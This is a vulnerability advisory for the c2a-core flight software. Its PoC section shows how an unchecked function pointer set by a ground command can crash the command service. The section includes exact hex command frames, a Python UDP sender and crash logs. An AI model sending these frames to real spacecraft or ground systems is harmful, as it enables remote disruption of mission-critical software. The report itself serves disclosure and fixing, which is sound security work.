### Overview

- Vendor : ISSL, The University of Tokyo
- Product : c2a-core
- Version : v3.10.1, develop commit e4bd719
- Vulnerability Class : Untrusted Pointer Dereference (CWE-822)

### Description

A vulnerability was identified in the telemetry-frame service of C2A core. `Cmd_TF_REGISTER_TLM()` of the file `TlmCmd/telemetry_frame.c` takes a 32-bit value from the received command, casts it to a telemetry-generator function pointer, and stores it directly into the telemetry generation table entry selected by another command parameter. The only validation is a range check on the table index; the pointer value itself is never checked, allow-listed, or privileged in any way. The command is registered in the ground command dispatch table, so the write is reachable from a plain command packet without any operator-side state. When a subsequent `TG_GENERATE_TLM` command requests the telemetry of that ID, `TF_generate_contents()` performs an indirect call through the overwritten entry, so the ground-supplied 32-bit value becomes the call target. Two UDP frames to the same instance — one registration, one generation — are sufficient; with the pointer set to the non-executable value 1, the dispatch path transfers control to it and the process terminates with SIGSEGV, reproduced in 8 out of 8 independent process runs.

### Vulnerability details

`TlmCmd/telemetry_frame.c:109-122` — the registration handler. Parameter 0 is the table index and parameter 1 is the 32-bit call target; the only check is the index bound, and line 120 stores the value behind an unchecked cast:

```c
CCP_CmdRet Cmd_TF_REGISTER_TLM(const CommonCmdPacket* packet)
{
  TLM_CODE tlm_id = (TLM_CODE)CCP_get_param_from_packet(packet, 0, uint8_t);
  uint32_t tlm_func = CCP_get_param_from_packet(packet, 1, uint32_t);

  if (tlm_id >= TF_MAX_TLMS)
  {
    // 登録指定位置がテレメトリ数上限を超えている場合は異常判定
    return CCP_make_cmd_ret_without_err_code(CCP_EXEC_ILLEGAL_PARAMETER);
  }

  telemetry_frame_.tlm_table[tlm_id].tlm_func = (TF_TLM_FUNC_ACK (*)(uint8_t*, uint16_t*, uint16_t))tlm_func;
  return CCP_make_cmd_ret_without_err_code(CCP_EXEC_SUCCESS);
}
```

`TlmCmd/telemetry_frame.h:11-13` — the telemetry table capacity:

```c
#define TF_TLM_PAGE_SIZE (64)                                    //!< テレメテーブルの1テレメトリパケット(=1ページ)に格納されるテレメ数
#define TF_TLM_PAGE_MAX  (4)                                     //!< テレメテーブルページ数（ページネーション用）
#define TF_MAX_TLMS      (TF_TLM_PAGE_SIZE * TF_TLM_PAGE_MAX)    //!< テレメテーブルサイズ．すなわち登録できる最大テレメ数
```

`TF_MAX_TLMS` is 256 (`TlmCmd/telemetry_frame.h:11-13`), so the check at line 114 only confines the index to the table. Nothing constrains `tlm_func`: there is no value or range validation, no restriction to in-image addresses, and the only comment in the handler (line 116) addresses the index bound. The write succeeds and the command is acknowledged with `CCP_EXEC_SUCCESS`.

`src_user/TlmCmd/command_definitions.c:102` — the command is placed in the ground command table:

```c
  cmd_table[Cmd_CODE_TF_REGISTER_TLM].cmd_func = Cmd_TF_REGISTER_TLM;
```

`src_user/TlmCmd/command_definitions.h:100` — the command code:

```c
  Cmd_CODE_TF_REGISTER_TLM = 0x0059,
```

`src_user/TlmCmd/command_definitions.c:363-364` — its two parameters are declared as 1 byte and 4 bytes:

```c
  cmd_table[Cmd_CODE_TF_REGISTER_TLM].param_size_infos[0].packed_info.bit.first = CA_PARAM_SIZE_TYPE_1BYTE;
  cmd_table[Cmd_CODE_TF_REGISTER_TLM].param_size_infos[0].packed_info.bit.second = CA_PARAM_SIZE_TYPE_4BYTE;
```

The example command database shipped with the core describes the command only as "テレメトリ登録コマンド" (a telemetry registration command; `src_core/Examples/minimum_user/src/src_user/Settings/TlmCmd/DataBase/CMD_DB/SAMPLE_MOBC_CMD_DB_CMD_DB.csv`).

`TlmCmd/packet_handler.c:239-243` — ground packets addressed to this OBC are handed to `CA_execute_cmd`:

```c
  if (CCP_get_apid(packet) == CCP_APID_TO_ME)
  {
    // 自分宛てのコマンドの場合は対応処理を呼び出し。
    return CA_execute_cmd(packet);
  }
```

`TlmCmd/command_analyze.c:70-82` — `CA_execute_cmd` invokes the table entry (`return cmd_func(packet);` at line 81):

```c
  cmd_func = command_analyze->cmd_table[cmd_code].cmd_func;

  if (cmd_func != NULL)
  {
    // ここで最低限のパラメタ長チェックをするが， bct_id_t など，内部定義を使っているものは各コマンド内部でもアサーションすること
    uint16_t param_len = CCP_get_param_len(packet);
    if (CA_ckeck_cmd_param_len(cmd_code, param_len) != CA_ACK_OK)
    {
      return CCP_make_cmd_ret(CCP_EXEC_ILLEGAL_LENGTH, (uint32_t)cmd_code);
    }

    return cmd_func(packet);
  }
```

`TlmCmd/telemetry_generator.c:139-147` — the generation command (`Cmd_CODE_TG_GENERATE_TLM = 0x0015`, `src_user/TlmCmd/command_definitions.h:32`) forwards the telemetry ID to the generator:

```c
CCP_CmdRet Cmd_TG_GENERATE_TLM(const CommonCmdPacket* packet)
{
  TLM_CODE tlm_id = (TLM_CODE)CCP_get_param_from_packet(packet, 0, uint8_t);
  ctp_dest_flags_t dest_flags = (ctp_dest_flags_t)CCP_get_param_from_packet(packet, 1, uint8_t);
  uint8_t dest_info = CCP_get_param_from_packet(packet, 2, uint8_t);
  uint8_t dump_num = CCP_get_param_from_packet(packet, 3, uint8_t);

  return TG_generate_tlm_(tlm_id, dest_flags, dest_info, dump_num);
}
```

`TlmCmd/telemetry_generator.c:237-240` — `TG_generate_tlm_` requests the telemetry contents:

```c
  ack = TF_generate_contents(tlm_id,
                             TG_ctp_.packet,
                             &packet_len,
                             TSP_MAX_LEN);
```

`TlmCmd/telemetry_frame.c:24-29` — the indirect call through the table entry:

```c
  TF_TLM_FUNC_ACK (*tlm_func)(uint8_t*, uint16_t*, uint16_t) = telemetry_frame->tlm_table[tlm_id].tlm_func;

  if (tlm_func != NULL)
  {
    return tlm_func(packet, len, max_len);
  }
```

The NULL test at line 26 is the only check the stored value ever passes through; any non-null 32-bit value written by the ground becomes the call target. The complete chain is therefore: registration frame → `PH_dispatch_command` → `CA_execute_cmd` → `Cmd_TF_REGISTER_TLM` writes `tlm_table[0].tlm_func = 0x00000001`; generation frame → `PH_dispatch_command` → `CA_execute_cmd` → `Cmd_TG_GENERATE_TLM` → `TG_generate_tlm_` → `TF_generate_contents` calls the injected pointer. Line numbers refer to the pristine sources at the version in the Overview, and the reproduction logs cite the same line numbers. The arkedge continuation repository (main branch at commit 2d718c0a) carries the same code: `telemetry_frame.c` and `command_analyze.c` match line for line, while its `telemetry_generator.c` handler is shifted by one line (138-146, call at 237 unchanged).

### PoC

The command codes in the frames below are the ones of the `src_user` configuration of the AOBC flight software repository `ut-issl/c2a-aobc` used for the reproduction. The `minimum_user` example configuration bundled with the core registers the same commands under different codes: `TF_REGISTER_TLM` 0x0059 → 0x006E, `TG_GENERATE_TLM` 0x0015 → 0x001B.

Send the following two raw UDP frames, in order, to the C2A command service on the same instance (the registration persists in the target's memory, so both frames must reach one process). Wait for the four-byte acknowledgement after the first frame.

| step | command | frame hex | acknowledgement |
|---|---|---|---|
| 1 | `TF_REGISTER_TLM`, tlm_id 0, func 0x00000001 | `590005000000000001` | `00000000` |
| 2 | `TG_GENERATE_TLM`, tlm_id 0 | `1500040000000000` | none (SIGSEGV) |

Each frame consists of a little-endian command ID, a little-endian declared parameter length and the parameter bytes. Frame 1 parameters are `tlm_id = 0x00` (uint8) followed by the call target `0x00000001` (uint32, big-endian in the parameter stream); frame 2 parameters are `tlm_id = 0`, `dest_flags = 0`, `dest_info = 0`, `dump_num = 0`. The attached `poc/inputs/c3_register.bin` and `poc/inputs/c3_generate.bin` contain exactly these bytes; `poc/inputs/c3_register_null.bin` is the identical registration frame with func = `0x00000000` for the null-pointer control. A minimal sender:

```python
import socket
import sys
import time

port = int(sys.argv[1])
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.settimeout(1.0)
for path in sys.argv[2:]:
    sock.sendto(open(path, "rb").read(), ("127.0.0.1", port))
    try:
        print(path, sock.recv(4096).hex())
    except socket.timeout:
        print(path, "timeout")
    time.sleep(0.15)
```

Run it with the two files in the listed order:

```bash
python poc/send_steps.py 23440 poc/inputs/c3_register.bin poc/inputs/c3_generate.bin
```

The sequence files `poc/seq_c3/c3_arm_r1.json` (crash run), `poc/seq_c3/c3_null_control.json` (null-pointer control) and `poc/seq_c3/reg1_init57_generate.json` (re-initialization control) record the exact frames of each recorded run; `poc/replay_c2a_sequences.py` replays such sequence files against a service binary and records acknowledgements and process exit status.

### Observation

The recorded UDP replay covers eight independent service processes: in all eight, the registration frame is acknowledged `00000000`, no acknowledgement is returned for the generation frame, and the process terminates with SIGSEGV (return code -11). First run of `poc/logs/udp_replay_results.json`:

```json
{
  "run_id": "c3_arm_r1",
  "frames_sent": 2,
  "acks": [
    {"index": 0, "frame": "590005000000000001", "ack_hex": "00000000", "response_status": 0},
    {"index": 1, "frame": "1500040000000000", "ack": "timeout", "returncode_after_timeout": -11}
  ],
  "status": "crashed",
  "returncode": -11
}
```

Under GDB the faulting instruction pointer is the injected value itself (pc = 0x1), and the backtrace places the fault at the indirect call in `TF_generate_contents` (`poc/logs/gdb_c3_stack.log`):

```text
Program received signal SIGSEGV, Segmentation fault.
0x0000000000000001 in ?? ()
#0  0x0000000000000001 in ?? ()
#1  0x00005555555620a2 in TF_generate_contents (tlm_id=Tlm_CODE_AOBC_OBC,
    packet=0x555555610e80 <TG_ctp_> "", len=0x7fffffffd832, max_len=240)
    at .../src_core/TlmCmd/telemetry_frame.c:28
#2  0x00005555555d7014 in TG_generate_tlm_ (tlm_id=Tlm_CODE_AOBC_OBC,
    dest_flags=0 '\000', dest_info=0 '\000', dump_num=0 '\000')
    at .../src_core/TlmCmd/telemetry_generator.c:237
#3  0x00005555555d6cc9 in Cmd_TG_GENERATE_TLM (packet=0x7fffffffd910)
    at .../src_core/TlmCmd/telemetry_generator.c:146
#4  0x000055555555f1da in CA_execute_cmd (packet=0x7fffffffd910)
    at .../src_core/TlmCmd/command_analyze.c:81
#5  0x00005555555611d3 in PH_dispatch_command (packet=0x7fffffffd910)
    at .../src_core/TlmCmd/packet_handler.c:242
#6  0x00005555555567e0 in handle_frame (data=0x7fffffffda10 "\025", len=8)
    at udp_c2a_service.c:62
#7  0x0000555555556a1e in main (argc=2, argv=0x7fffffffeb48)
    at udp_c2a_service.c:103
```

Control reached the ground-supplied address 0x1 at the indirect call of `telemetry_frame.c:28`, which demonstrates the indirect-call primitive directly; the SIGSEGV is the fault of that transfer, not an unrelated failure. The AddressSanitizer build shows the same signature in 3 out of 3 repeat runs (`poc/logs/h4_seq_trigger_r1.log` through `r3.log`; the initial run is `poc/logs/h4_sequence_trigger.log`):

```text
==1721208==ERROR: AddressSanitizer: SEGV on unknown address 0x000000000001 (pc 0x000000000001 bp 0x7fffbd092000 sp 0x7fffbd091fc8 T0)
==1721208==The signal is caused by a READ memory access.
```

Three controls isolate the injected pointer as the cause. With func = `0x00000000` the generation frame returns execution status 2 (`CCP_EXEC_ILLEGAL_PARAMETER`) and the process survives the full observation window (`poc/logs/h5_sequence_null.log`, `c3_null_control` in `poc/logs/udp_replay_results.json`): the NULL test at line 26 absorbs a null pointer, so a crash requires a non-null injected value. Registering func = 1 and then sending `TF_INIT` (0x57), which re-initializes the telemetry table, followed by the generation frame keeps the process alive with all three commands acknowledged `00000000` (`poc/logs/tf_init_control_results.json`, run `reg1_init57_generate`): the corrupted entry is ordinary table state that the intended initialization command restores. The generation frame alone on the untouched table returns success (`poc/logs/h3_generate_alone.log`), so the second frame does not crash by itself.

The demonstrated impact is a ground-reachable overwrite of the telemetry generation table with an arbitrary 32-bit value and an indirect call through that value; with a non-executable target the result is a remotely triggered SIGSEGV that terminates the command service. This report does not claim remote code execution beyond the demonstrated transfer of control to the supplied address.

### References

- https://github.com/ut-issl/c2a-core (C2A core upstream, version under report)
- https://github.com/arkedge/c2a-core (continuation repository for v4 and later; main at commit 2d718c0a contains the same code)
